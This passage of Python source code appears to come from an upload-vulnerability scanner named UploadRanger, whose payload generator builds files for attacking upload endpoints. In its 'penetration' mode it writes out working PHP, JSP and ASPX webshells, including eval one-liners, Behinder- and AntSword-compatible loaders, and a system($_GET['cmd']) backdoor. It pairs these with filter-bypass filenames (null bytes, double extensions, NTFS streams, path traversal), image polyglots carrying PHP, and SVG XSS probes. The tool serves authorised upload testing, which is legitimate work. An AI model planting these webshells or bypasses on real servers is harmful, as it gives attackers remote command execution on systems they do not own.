            return f"<?php @eval($_POST['{password}']); ?>".encode()
        elif shell_type == "Base64免杀":
            return f"<?php $c=base64_decode($_POST['{password}']);@assert($c); ?>".encode()
        elif shell_type == "冰蝎兼容":
            return f"""<?php
@session_start();
$key='{password}';
$post=file_get_contents("php://input");
if(!$post){{exit;}}
$key=md5($key);
$iv=md5(md5($key));
$post=openssl_decrypt($post,"AES-128-CBC",$key,OPENSSL_RAW_DATA,$iv);
$post=unserialize($post);
$func=$post['func'];
$param=$post['param'];
$func($param);
?>""".encode()
        elif shell_type == "蚁剑兼容":
            # 蚁剑标准一句话木马，使用默认密码 ant
            return "<?php @eval($_POST['ant']); ?>".encode()
        else:
            return f"<?php @eval($_POST['{password}']); ?>".encode()
    
    def _generate_jsp_webshell(self, password: str, shell_type: str = "基础eval") -> bytes:
        """根据类型生成JSP WebShell"""
        if shell_type == "基础eval":
            return f"""<%@ page import="java.io.*" %>
<% if(request.getParameter("{password}")!=null) {{
    String cmd=request.getParameter("{password}");
    Process p=Runtime.getRuntime().exec(cmd);
    BufferedReader br=new BufferedReader(new InputStreamReader(p.getInputStream()));
    String s;
    while((s=br.readLine())!=null){{out.println(s);}}
}} %>""".encode()
        elif shell_type == "冰蝎兼容":
            return f"""<%!
class U extends ClassLoader{{U(ClassLoader c){{super(c);}}
    public Class g(byte[] b){{return super.defineClass(b,0,b.length);}}
}}
%>
<% String cls=request.getParameter("{password}");
    if(cls!=null){{
        new U(this.getClass().getClassLoader()).g(new sun.misc.BASE64Decoder().decodeBuffer(cls)).newInstance().equals(pageContext);
    }}%>""".encode()
        elif shell_type == "蚁剑兼容":
            # 蚁剑JSP一句话木马
            return f"""<%@ page import="java.io.*" %>
<% if(request.getParameter("ant")!=null) {{
    String cmd=request.getParameter("ant");
    Process p=Runtime.getRuntime().exec(cmd);
    BufferedReader br=new BufferedReader(new InputStreamReader(p.getInputStream()));
    String s;
    while((s=br.readLine())!=null){{out.println(s);}}
}} %>""".encode()
        else:
            return f"""<%@ page import="java.io.*" %>
<% if(request.getParameter("{password}")!=null) {{
    String cmd=request.getParameter("{password}");
    Process p=Runtime.getRuntime().exec(cmd);
    BufferedReader br=new BufferedReader(new InputStreamReader(p.getInputStream()));
    String s;
    while((s=br.readLine())!=null){{out.println(s);}}
}} %>""".encode()
    
    def _generate_aspx_webshell(self, password: str, shell_type: str = "基础eval") -> bytes:
        """根据类型生成ASPX WebShell"""
        if shell_type == "基础eval":
            return f"""<%@ Page Language="C#"%>
<%if(Request["{password}"]!=null){{
    System.Diagnostics.Process p=new System.Diagnostics.Process();
    p.StartInfo.FileName=Request["{password}"];
    p.StartInfo.UseShellExecute=false;
    p.StartInfo.RedirectStandardOutput=true;
    p.Start();
    Response.Write(p.StandardOutput.ReadToEnd());
}}%>""".encode()
        elif shell_type == "冰蝎兼容":
            return f"""<%@ Page Language="C#" validateRequest="false" %>
<% System.Reflection.Assembly.Load(Request.BinaryRead(Request.ContentLength)).CreateInstance("U").Equals(Request.Form["{password}"]); %>""".encode()
        elif shell_type == "蚁剑兼容":
            # 蚁剑ASPX一句话木马
            return f"""<%@ Page Language="C#"%>
<%if(Request["ant"]!=null){{
    System.Diagnostics.Process p=new System.Diagnostics.Process();
    p.StartInfo.FileName=Request["ant"];
    p.StartInfo.UseShellExecute=false;
    p.StartInfo.RedirectStandardOutput=true;
    p.Start();
    Response.Write(p.StandardOutput.ReadToEnd());
}}%>""".encode()
        else:
            return f"""<%@ Page Language="C#"%>
<%if(Request["{password}"]!=null){{
    System.Diagnostics.Process p=new System.Diagnostics.Process();
    p.StartInfo.FileName=Request["{password}"];
    p.StartInfo.UseShellExecute=false;
    p.StartInfo.RedirectStandardOutput=true;
    p.Start();
    Response.Write(p.StandardOutput.ReadToEnd());
}}%>""".encode()
    
    def _generate_payloads(self, max_limit: Optional[int] = 200, selected_extensions: Optional[List[str]] = None, 
                          scan_mode: str = "security", webshell_config: Optional[dict] = None) -> List[dict]:
        """生成测试 payloads；max_limit 为 None 时返回完整列表（供指纹过滤后再截断）。

        【BUG-2/3/10修复】调整顺序：高价值绕过扩展名优先；删除与批量section重叠的硬编码列表；
        大小写绕过仅对真正受黑名单限制的扩展名（php/asp/aspx/jsp）生成。
        
        Args:
            max_limit: 最大payload数量限制
            selected_extensions: 用户选择的后缀列表，如 [".php", ".phtml", ".asp"]
            scan_mode: 扫描模式 - security(安全测试) / penetration(渗透测试)
            webshell_config: WebShell配置 {'enabled': True, 'password': 'xxx', 'type': 'xxx'}
        """
        payloads = []
        
        # 获取扫描模式配置
        is_penetration = scan_mode == "penetration"
        shell_pwd = (webshell_config or {}).get("password", "UploadRanger") if is_penetration else "test"
        shell_type = (webshell_config or {}).get("type", "基础eval") if is_penetration else ""
        
        # 解析用户选择的后缀（去掉点号）
        if selected_extensions:
            selected_exts_clean = [ext.lstrip('.') for ext in selected_extensions]
        else:
            selected_exts_clean = None  # None表示全部允许

        # 根据模式选择内容
        from config import VERSION
        if is_penetration:
            # 渗透测试模式 - 使用WebShell内容
            php_content = self._generate_php_webshell(shell_pwd, shell_type)
            jsp_content = self._generate_jsp_webshell(shell_pwd, shell_type)
            aspx_content = self._generate_aspx_webshell(shell_pwd, shell_type)
        else:
            # 安全测试模式 - 使用纯文本内容（不含可执行代码）
            php_content = self._generate_harmless_content("PHP", f"UploadRanger v{VERSION}")
            jsp_content = self._generate_harmless_content("JSP", f"UploadRanger v{VERSION}")
            aspx_content = self._generate_harmless_content("ASP.NET", f"UploadRanger v{VERSION}")
            # 【新增】安全模式执行探针：按已选后缀为 php/jsp/aspx 各追加一个
            # 仅回显本轮随机标识的无害文件，用于验证上传目录是否真的解析脚本
            # （验证段要求"回显 nonce 且响应字节 != 原文件"才算执行证据）。
            # 渗透模式不追加，webshell 路径保持原状。
            exec_probe_langs = (("php", "PHP"), ("jsp", "JSP"), ("aspx", "ASP.NET"))
            probe_nonce = getattr(self, '_scan_nonce', '')
            for probe_ext, probe_lang in exec_probe_langs:
                if selected_exts_clean is None or probe_ext in selected_exts_clean:
                    payloads.append({
                        "type": f"exec_probe_{probe_ext}",
                        "ext": probe_ext,
                        "filename": f"probe_{probe_nonce}.{probe_ext}",
                        "content": self._generate_exec_probe(probe_lang, probe_nonce),
                        "desc": "无害执行探针(仅回显随机标识)",
                    })

        # 1. 标准WebShell
        # 注意：安全测试模式下，这些也会生成但内容是无害的

        # 只添加用户选择的后缀
        if selected_exts_clean is None or 'php' in selected_exts_clean:
            payloads.append({"type": "php_shell", "ext": "php", "content": php_content, "desc": "标准PHP Shell"})
        if selected_exts_clean is None or 'jsp' in selected_exts_clean:
            payloads.append({"type": "jsp_shell", "ext": "jsp", "content": jsp_content, "desc": "标准JSP Shell"})
        if selected_exts_clean is None or 'aspx' in selected_exts_clean:
            payloads.append({"type": "aspx_shell", "ext": "aspx", "content": aspx_content, "desc": "标准ASPX Shell"})

        # 1.5 【新增】MIME类型伪造 - 专门针对只检查$_FILES['type']的PHP漏洞
        # 保持恶意扩展名，但伪造Content-Type为图片类型
        mime_fake_payloads = [
            ("php", "image/jpeg", php_content),
            ("php", "image/png", php_content),
            ("php", "image/gif", php_content),
            ("php", "image/bmp", php_content),
            ("php", "image/webp", php_content),
            ("asp", "image/jpeg", aspx_content),
            ("aspx", "image/jpeg", aspx_content),
            ("jsp", "image/jpeg", jsp_content),
        ]
        for ext, fake_mime, content in mime_fake_payloads:
            payloads.append({
                "type": f"mime_fake_{fake_mime.replace('/', '_')}",
                "ext": ext,
                "filename": f"shell.{ext}",
                "content": content,
                "desc": f"MIME伪造 {fake_mime} -> .{ext}",
                "fake_content_type": fake_mime,  # 关键：标记需要伪造的Content-Type
            })

        # 2. 【BUG-2修复】PHP扩展名变体 - 黑名单外的有效绕过排在最前
        # 优先测试不在常见黑名单(.php/.asp/.aspx/.jsp)里的变体
        php_bypass_exts = ["phtml", "pht", "phar", "php3", "php4", "php5", "php7", "phps"]
        for ext in php_bypass_exts:
            payloads.append({
                "type": f"php_variant_{ext}",
                "ext": ext,
                "content": php_content,
                "desc": f"PHP变体 .{ext}"
            })

        # 注：section 3（硬编码double_exts）已删除 - 【BUG-3修复】
        # 所有双扩展名组合由下方 section 14a 统一生成，避免重复
        base_name = "shell"
        
        # 4. 空字节注入 - 【新增】更多变体
        null_byte_variants = [
            ("shell.php%00.jpg", "php%00.jpg"),
            ("shell.php%2500.jpg", "php%2500.jpg"),
            ("shell.php\\x00.jpg", "php\\x00.jpg"),
            ("shell.php\\0.jpg", "php\\0.jpg"),
            ("shell.php%2500.png", "php%2500.png"),
            ("shell.php%2500.gif", "php%2500.gif"),
        ]
        for filename, ext in null_byte_variants:
            payloads.append({
                "type": "null_byte_injection",
                "ext": ext,
                "filename": filename,
                "content": php_content,
                "desc": f"空字节注入 {filename}"
            })
        
        # 5. Polyglots / 魔术字节 - 【新增】更多类型
        gif_polyglot = b"GIF89a" + php_content
        payloads.append({
            "type": "polyglot_gif",
            "ext": "php",
            "filename": "logo.gif.php",
            "content": gif_polyglot,
            "desc": "GIF89a Polyglot"
        })
        
        png_magic = b"\x89PNG\r\n\x1a\n"
        png_content = png_magic + php_content
        payloads.append({
            "type": "magic_png",
            "ext": "php",
            "filename": "image.png.php",
            "content": png_content,
            "desc": "PNG魔术字节 + PHP"
        })
        
        jpg_magic = b"\xff\xd8\xff\xe0\x00\x10JFIF"
        jpg_content = jpg_magic + php_content
        payloads.append({
            "type": "magic_jpg",
            "ext": "php",
            "filename": "image.jpg.php",
            "content": jpg_content,
            "desc": "JPEG魔术字节 + PHP"
        })

        # 5.5 【新增】结构注入型 polyglot（真实底图，二轮审计在线实测缺口）：
        # magic_* 只是"签名+PHP文本"，会被 getimagesize/后端内容校验（如
        # ctf.show web02 型）拒绝；只有把 PHP 代码嵌入真实图片结构的
        # PNG tEXt / JPEG COM 段才能同时通过内容校验与 PHP 执行。
        # 探针代码 echo 本轮 nonce：执行后标签被消费、nonce 回显，
        # 与既有的 verified_execution 判定（回显 nonce + 响应≠原文 + 标签消失）闭环。
        try:
            import io as _io
            from PIL import Image as _PILImage
            # 注意:async_scanner 在 core/ 包内,polyglot_builder 在 payloads/ 包,
            # 相对导入 .polyglot_builder 会解析到 core.polyglot_builder(不存在)被
            # except 静默吞掉——必须用绝对导入(二轮在线实测踩坑)。
            from payloads.polyglot_builder import PolyglotBuilder as _PB
            _pb = _PB()
            _probe_php = (
                f"<?php echo 'UploadRanger_{self._scan_nonce}'; ?>"
                if getattr(self, "_scan_nonce", "") else "<?php echo 'UploadRanger'; ?>"
            )
            _buf = _io.BytesIO()
            _PILImage.new(
                'RGB', (16, 16),
                (random.randint(150, 255), random.randint(150, 255), random.randint(150, 255)),
            ).save(_buf, 'PNG')
            _png_bytes = _buf.getvalue()
            _struct_png = _pb.create_png_text_php(_png_bytes, _probe_php)
            payloads.append({
                "type": "polyglot_png_struct",
                "ext": "php",
                "filename": f"probe_{self._scan_nonce or 'img'}.png.php",
                "content": _struct_png,
                "desc": "PNG结构注入型图片马(真实底图,可过后端内容校验)",
            })
            _buf2 = _io.BytesIO()
            _PILImage.new(
                'RGB', (16, 16),
                (random.randint(150, 255), random.randint(150, 255), random.randint(150, 255)),
            ).save(_buf2, 'JPEG', quality=85)
            _struct_jpg = _pb.create_jpeg_com_php(_buf2.getvalue(), _probe_php)
            # 【M6】GD 模拟抗性自检：test_gd_resistance 接入生成回路，
            # 结果记录到 self._m6_selfcheck，由 scan() 显式输出（失败可见）。
            # 注意：GD 实测（v1.4.0 M6 实验）为全量重编码，自检通过仅说明
            # "在保留元数据的管线（PIL/部分 ImageMagick）下存活"，
            # 不代表可通过 PHP GD 二次渲染。
            _m6_selfcheck = getattr(self, "_m6_selfcheck", [])
            for _chk_name, _chk_data in (("polyglot_png_struct", _struct_png),
                                         ("polyglot_jpg_struct", _struct_jpg)):
                try:
                    _chk_ok, _chk_msg = _pb.test_gd_resistance(_chk_data)
                except Exception as _chk_exc:
                    _chk_ok, _chk_msg = False, f"自检异常: {_chk_exc}"
                _m6_selfcheck.append({"payload": _chk_name, "passed": _chk_ok, "detail": _chk_msg})
            self._m6_selfcheck = _m6_selfcheck
            payloads.append({
                "type": "polyglot_jpg_struct",
                "ext": "php",
                "filename": f"probe_{self._scan_nonce or 'img'}.jpg.php",
                "content": _struct_jpg,
                "desc": "JPEG COM段注入型图片马(真实底图)",
            })
        except Exception:
            # 底图生成失败不阻断扫描（极旧 PIL 环境等），保留简化版 payload
            pass

        # 最终扩展名为图片的安全样本，用于验证“仅检查文件头”的上传点。
        # 与上面的 .php 组合体不同，它们会在用户选择 jpg/png/gif 时进入队列。
        magic_image_payloads = [
            ("jpg", "magic_image_jpg", jpg_magic, "JPEG 魔术字节图片名"),
            ("png", "magic_image_png", png_magic, "PNG 魔术字节图片名"),
            ("gif", "magic_image_gif", b"GIF89a", "GIF 魔术字节图片名"),
        ]
        for ext, payload_type, signature, desc in magic_image_payloads:
            payloads.append({
                "type": payload_type,
                "ext": ext,
                "filename": f"uploadranger_magic.{ext}",
                "content": signature + php_content,
                "fake_content_type": f"image/{'jpeg' if ext == 'jpg' else ext}",
                "desc": desc,
            })
        
        # 6. XSS SVG - 【新增】更多XSS payload
        svg_payloads = [
            b'<svg xmlns="http://www.w3.org/2000/svg" onload="console.log(\'UploadRanger\')"></svg>',
            b'<svg xmlns="http://www.w3.org/2000/svg" onload="console.log(1)"></svg>',
            b'<svg/onload=console.log(document.domain)>',
            b'<img src=x onerror=console.log(1)>',
        ]
        for i, svg in enumerate(svg_payloads):
            payloads.append({
                "type": f"xss_svg_{i}",
                "ext": "svg",
                "content": svg,
                "desc": f"XSS via SVG #{i+1}"
            })
        
        # 7. EICAR测试文件
        eicar_content = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
        payloads.append({"type": "eicar", "ext": "txt", "content": eicar_content, "desc": "EICAR测试文件"})
        
        # 8. 尾部点号绕过 (Windows)
        payloads.append({
            "type": "trailing_dot",
            "ext": "php.",
            "filename": "shell.php.",
            "content": php_content,
            "desc": "尾部点号绕过 shell.php."
        })
        
        # 9. 备用数据流 (Windows NTFS)
        payloads.append({
            "type": "alternate_data_stream",
            "ext": "php",
            "filename": "shell.php::$DATA",
            "content": php_content,
            "desc": "NTFS备用数据流 shell.php::$DATA"
        })
        
        # 10. 分号绕过 (IIS)
        payloads.append({
            "type": "semicolon_bypass",
            "ext": "php",
            "filename": "shell.asp;.jpg",
            "content": aspx_content,
            "desc": "分号绕过 (IIS) shell.asp;.jpg"
        })
        payloads.append({
            "type": "semicolon_bypass_jsp",
            "ext": "jsp",
            "filename": "shell.jsp;.jpg",
            "content": jsp_content,
            "desc": "分号绕过 (IIS) shell.jsp;.jpg"
        })
        
        # 11. 【删除】.htaccess 覆盖攻击已移除（安全风险）
        
        # 12. 文件包含 payload（安全模式为纯文本，渗透模式为真实内容）
        from config import VERSION
        safe_include_content = f"<!-- Security Test File - UploadRanger v{VERSION} -->"
        if is_penetration:
            include_payloads = [
                ("shell.php.txt", b"<?php system($_GET['cmd']); ?>"),
                ("config.php.bak", b"<?php system($_GET['cmd']); ?>"),
                ("index.php~", b"<?php system($_GET['cmd']); ?>"),
            ]
        else:
            include_payloads = [
                ("shell.php.txt", safe_include_content.encode()),
                ("config.php.bak", safe_include_content.encode()),
                ("index.php~", safe_include_content.encode()),
            ]
        for filename, content in include_payloads:
            payloads.append({
                "type": "file_include",
                "ext": filename.split('.')[-1],
                "filename": filename,
                "content": content,
                "desc": f"文件包含 {filename}"
            })
        
        # 13. 【新增】更多 ASP/ASPX 变体
        asp_variants = ["asp", "asa", "cer", "aspx", "ashx", "asmx", "asax"]
        for ext in asp_variants:
            payloads.append({
                "type": f"asp_variant_{ext}",
                "ext": ext,
                "content": aspx_content,
                "desc": f"ASP变体 .{ext}"
            })

        # 13.5 Windows可执行文件上传测试
        # 安全模式：纯文本内容；渗透模式：PE文件头
        from config import VERSION
        if is_penetration:
            pe_header = b"MZ" + b"\x00" * 58 + b"PE\x00\x00" + b"\x00" * 20
            exe_content = pe_header + f"<!-- UploadRanger v{VERSION} -->".encode()
        else:
            exe_content = f"<!-- Security Test File (EXE Placeholder) - UploadRanger v{VERSION} -->".encode()
        
        # Windows可执行文件扩展名
        exe_exts = [
            ("exe", "Windows可执行文件"),
            ("scr", "屏幕保护程序"),
            ("pif", "程序信息文件"),
            ("com", "DOS可执行文件"),
            ("dll", "动态链接库"),
        ]
        
        for ext, desc in exe_exts:
            payloads.append({
                "type": f"windows_executable_{ext}",
                "ext": ext,
                "content": exe_content,
                "desc": f"Windows {desc} .{ext}"
            })
            # 双扩展名绕过
            payloads.append({
                "type": f"windows_executable_{ext}_double",
                "ext": ext,
                "filename": f"shell.{ext}.jpg",
                "content": exe_content,
                "desc": f"Windows {desc} 双扩展名 .{ext}.jpg",
                "fake_content_type": "image/jpeg"
            })
            # 空字节绕过
            payloads.append({
                "type": f"windows_executable_{ext}_null",
                "ext": ext,
                "filename": f"shell.{ext}%00.jpg",
                "content": exe_content,
                "desc": f"Windows {desc} 空字节 .{ext}%00.jpg",
                "fake_content_type": "image/jpeg"
            })
            # 尾部点号（Windows特性）
            payloads.append({
                "type": f"windows_executable_{ext}_dot",
                "ext": ext,
                "filename": f"shell.{ext}.",
                "content": exe_content,
                "desc": f"Windows {desc} 尾部点号 .{ext}.",
            })
            # ADS备用数据流
            payloads.append({
                "type": f"windows_executable_{ext}_ads",
                "ext": ext,
                "filename": f"shell.{ext}::$DATA",
                "content": exe_content,
                "desc": f"Windows {desc} ADS .{ext}::$DATA",
            })
        
        # Windows脚本文件（安全模式：纯文本；渗透模式：真实脚本）
        if is_penetration:
            bat_content = b"@echo off\r\necho UploadRanger_Penetration_Test\r\n"
            ps1_content = b"Write-Output 'UploadRanger_PS1_Test'\r\n"
            vbs_content = b"WScript.Echo \"UploadRanger_VBS_Test\"\r\n"
        else:
            bat_content = f"@REM Security Test Script - UploadRanger v{VERSION}\r\n@REM This is a harmless test file\r\n".encode()
            ps1_content = f"# Security Test Script - UploadRanger v{VERSION}\r\n# This is a harmless test file\r\n".encode()
            vbs_content = f"' Security Test Script - UploadRanger v{VERSION}\r\n' This is a harmless test file\r\n".encode()
        
        script_payloads = [
            ("bat", bat_content, "批处理文件"),
            ("cmd", bat_content, "命令脚本"),
            ("ps1", ps1_content, "PowerShell脚本"),
            ("vbs", vbs_content, "VBScript"),
            ("js", (b"// UploadRanger_JS_Test" if is_penetration else f"// Security Test Script - UploadRanger v{VERSION}".encode()), "JScript"),
            ("hta", (b"<script>alert('UploadRanger_HTA_Test')</script>" if is_penetration else f"<!-- Security Test File - UploadRanger v{VERSION} -->".encode()), "HTML应用程序"),
            ("wsf", (b"<job><script language=\"JScript\">WScript.Echo('UploadRanger_WSF_Test')</script></job>" if is_penetration else f"<!-- Security Test File - UploadRanger v{VERSION} -->".encode()), "Windows脚本文件"),
        ]
        
        for ext, content, desc in script_payloads:
            if isinstance(content, bytes):
                pass
            else:
                content = content.encode()
            payloads.append({
                "type": f"windows_script_{ext}",
                "ext": ext,
                "content": content,
                "desc": f"Windows {desc} .{ext}"
            })
            # 双扩展名绕过
            payloads.append({
                "type": f"windows_script_{ext}_double",
                "ext": ext,
                "filename": f"shell.{ext}.txt",
                "content": content,
                "desc": f"Windows {desc} 双扩展名 .{ext}.txt",
                "fake_content_type": "text/plain"
            })

        # 14. 扩展：批量绕过变体（用于把"Payload上限"真正变成"可扩展的词库"）
        # 【删除】压缩包相关已移除（zip、rar、7z、tar、gz、bz2）
        # 用户明确选择但词库没有专用变体的格式，至少发送一次安全探测，
        # 避免 GUI 显示已选择却实际请求数为 0。
        generic_content = f"UploadRanger format probe v{VERSION}\n".encode()
        specialized_exts = {str(p.get("ext", "")).lower().lstrip(".") for p in payloads}
        if selected_exts_clean is not None:
            for selected_ext in selected_exts_clean:
                selected_ext = selected_ext.lower().lstrip(".")
                if selected_ext in specialized_exts:
                    continue
                if selected_ext == "htaccess":
                    payloads.append({
                        "type": "htaccess_probe",
                        "ext": "htaccess",
                        "filename": ".htaccess",
                        "content": b"# UploadRanger harmless configuration probe\n",
                        "fake_content_type": "text/plain",
                        "desc": ".htaccess 安全上传探测",
                    })
                else:
                    payloads.append({
                        "type": f"generic_format_{selected_ext or 'bin'}",
                        "ext": selected_ext or "bin",
                        "filename": f"uploadranger_probe.{selected_ext or 'bin'}",
                        "content": generic_content,
                        "fake_content_type": "application/octet-stream",
                        "desc": f"通用格式上传探测 .{selected_ext or 'bin'}",
                    })

        safe_exts = [
            "jpg", "jpeg", "png", "gif", "bmp", "webp", "ico", "svg",
            "txt", "log", "csv", "json", "xml", "yml", "yaml", "ini",
            "html", "htm", "css", "js", "map",
            "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx",
            "mp3", "mp4", "avi", "mov",
        ]
        # 【BUG-2修复】黑名单外的高效绕过扩展名排在前面，.php/.asp等常见黑名单排在后面
        malicious_variants = [
            # 优先：不在常见黑名单里，成功率高
            ("phtml", php_content),
            ("pht", php_content),
            ("phar", php_content),
            ("php3", php_content),
            ("php4", php_content),
            ("php5", php_content),
            ("php7", php_content),
            ("jspx", jsp_content),
            ("jspf", jsp_content),
            ("ashx", aspx_content),
            ("asmx", aspx_content),
            ("asax", aspx_content),
            ("asa", aspx_content),
            ("cer", aspx_content),
            # 后置：常见黑名单扩展名，多数情况下会被拦截
            ("php", php_content),
            ("jsp", jsp_content),
            ("aspx", aspx_content),
            ("asp", aspx_content),
        ]

        # 【BUG-10修复】大小写绕过仅对真正受黑名单限制的扩展名有意义
        # phtml/phar/php3/php4/php5/pht 本身不在常见黑名单，大小写变体无意义
        blacklisted_exts_for_case_bypass = {
            "php": php_content,
            "asp": aspx_content,
            "aspx": aspx_content,
            "jsp": jsp_content,
        }

        def _add_filename_payload(typ: str, filename: str, content: bytes, desc: str):
            payloads.append(
                {
                    "type": typ,
                    "ext": filename.rsplit(".", 1)[-1] if "." in filename else "bin",
                    "filename": filename,
                    "content": content,
                    "desc": desc,
                }
            )

        # 14a. 双扩展名组合（shell.{mal}.{safe} / shell.{safe}.{mal}）
        for mal_ext, mal_content in malicious_variants:
            for safe in safe_exts:
                _add_filename_payload(
                    f"double_ext_{mal_ext}_{safe}",
                    f"{base_name}.{mal_ext}.{safe}",
                    mal_content,
                    f"双扩展名 {mal_ext}.{safe}",
                )
                _add_filename_payload(
                    f"double_ext_{safe}_{mal_ext}",
                    f"{base_name}.{safe}.{mal_ext}",
                    mal_content,
                    f"反向双扩展名 {safe}.{mal_ext}",
                )

        # 14b. 【BUG-10修复】大小写绕过仅对黑名单扩展名（php/asp/aspx/jsp）生成
        # 【BUG-3修复】capitalize 与 first_upper_rest_lower 对短扩展名结果相同，去掉冗余
        case_variant_funcs = [
            lambda s: s.upper(),       # PHP / ASP / ASPX / JSP
            lambda s: s.capitalize(),  # Php / Asp / Aspx / Jsp
        ]
        for mal_ext, mal_content in blacklisted_exts_for_case_bypass.items():
            for fn_case in case_variant_funcs:
                v = fn_case(mal_ext)
                _add_filename_payload(
                    f"case_bypass_{mal_ext}",
                    f"{base_name}.{v}",
                    mal_content,
                    f"大小写绕过 .{v}",
                )

        # 14c. 特殊字符/分隔符（IIS/代理/后端解析差异）
        for mal_ext, mal_content in malicious_variants:
            _add_filename_payload(
                f"special_sep_{mal_ext}",
                f"{base_name}.{mal_ext};.jpg",
                mal_content,
                f"分隔符绕过 {mal_ext};.safe",
            )
            _add_filename_payload(
                f"space_bypass_{mal_ext}",
                f"{base_name}.{mal_ext} .jpg",
                mal_content,
                f"空格绕过 {mal_ext} .safe",
            )
            _add_filename_payload(
                f"trailing_space_{mal_ext}",
                f"{base_name}.{mal_ext} ",
                mal_content,
                f"尾随空格 .{mal_ext}␠",
            )

        # 14d. 路径穿越（仅文件名层面，真实是否可用取决于服务端拼接方式）
        traversal_prefixes = ["../", "..\\", "..%2f", "..%5c", ".%2e/", ".%2e%2e/"]
        for mal_ext, mal_content in malicious_variants:
            for pref in traversal_prefixes:
                _add_filename_payload(
                    f"path_traversal_{mal_ext}",
                    f"{pref}{base_name}.{mal_ext}",
                    mal_content,
                    f"路径穿越 {pref}{base_name}.{mal_ext}",
                )
        
        # 【BUG-3修复】全局去重：硬编码 section 与批量 section 可能存在重名，
        # 按文件名去重（随机名的 payload 无 filename 键，不参与去重）
        seen_filenames: set = set()
        deduped: List[dict] = []
        for p in payloads:
            fn = p.get("filename")
            if fn:
                if fn in seen_filenames:
                    continue
                seen_filenames.add(fn)
            deduped.append(p)
        
        # 【新增】根据用户选择的后缀过滤payloads
        if selected_exts_clean is not None:
            filtered: List[dict] = []
            for p in deduped:
                payload_ext = p.get("ext", "")
                # selected_extensions 是严格的目标扩展名过滤器；不能因为 payload 属于
                # “恶意变体”就绕过用户选择，否则选 jpg 仍会发送 PHP/ASP，造成配置失真。
                if payload_ext in selected_exts_clean:
                    filtered.append(p)
            deduped = filtered

        if max_limit is not None:
            return deduped[:max_limit]
        return deduped
    
    def stop(self):
        """停止扫描"""
        self.running = False


_BUILTIN_ASYNC_PAYLOAD_COUNT: Optional[int] = None


def get_builtin_async_payload_count() -> int:
    """内置异步快速扫描词库条数（与 Payload 数量上限取 min 后才是实际请求数）。"""
    global _BUILTIN_ASYNC_PAYLOAD_COUNT
    if _BUILTIN_ASYNC_PAYLOAD_COUNT is None:
        _BUILTIN_ASYNC_PAYLOAD_COUNT = len(AsyncScanner()._generate_payloads(None))
    return _BUILTIN_ASYNC_PAYLOAD_COUNT
